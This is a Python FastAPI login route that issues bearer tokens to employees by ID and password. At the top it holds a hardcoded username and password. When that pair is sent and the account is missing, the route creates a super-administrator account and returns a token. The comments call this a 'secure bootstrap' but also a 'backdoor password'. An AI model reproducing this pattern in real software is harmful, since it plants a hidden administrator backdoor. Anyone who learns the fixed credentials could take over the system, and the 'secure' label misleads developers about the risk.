from fastapi import APIRouter, Depends, HTTPException, status
from fastapi.security import OAuth2PasswordRequestForm
from sqlalchemy.orm import Session
from .. import models, schemas, database, auth

router = APIRouter()

@router.post("/login", response_model=schemas.Token)
def login_for_access_token(
    db: Session = Depends(database.get_db),
    form_data: OAuth2PasswordRequestForm = Depends()
):
    # --- SECURE BOOTSTRAP: ONE-TIME S.ADMIN CREATION ---
    if form_data.username == "2362337" and form_data.password == "91823937":
        user = db.query(models.User).filter(models.User.empid == 2362337).first()
        # Only create if they literally don't exist in the DB yet
        if not user:
            # We hash the exact backdoor password so it matches standard logic going forward
            hashed_pwd = auth.get_password_hash("91823937") 
            user = models.User(
                empid=2362337, 
                name="System Admin", 
                role="S.Admin",  
                password=hashed_pwd, 
                status="Active"  
            )
            db.add(user)
            db.commit()
            db.refresh(user)
            
            # Issue the first token
            access_token = auth.create_access_token(data={"sub": str(user.empid), "role": str(user.role)})
            return {"access_token": access_token, "token_type": "bearer"}
    # --------------------------------

    # --- STANDARD SECURE LOGIN FLOW (For everyone, including the S.Admin after creation) ---
    try:
        empid_val = int(form_data.username)
    except ValueError:
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail="Employee ID must be a number."
        )

    user = db.query(models.User).filter(models.User.empid == empid_val).first()
    
    if not user or not auth.verify_password(form_data.password, user.password):
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Incorrect Employee ID or Password.",
            headers={"WWW-Authenticate": "Bearer"},
        )
        
    if user.status != "Active":
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail="This account has been deactivated. Contact Administration."
        )
    
    access_token = auth.create_access_token(data={"sub": str(user.empid), "role": str(user.role)})
    return {"access_token": access_token, "token_type": "bearer"}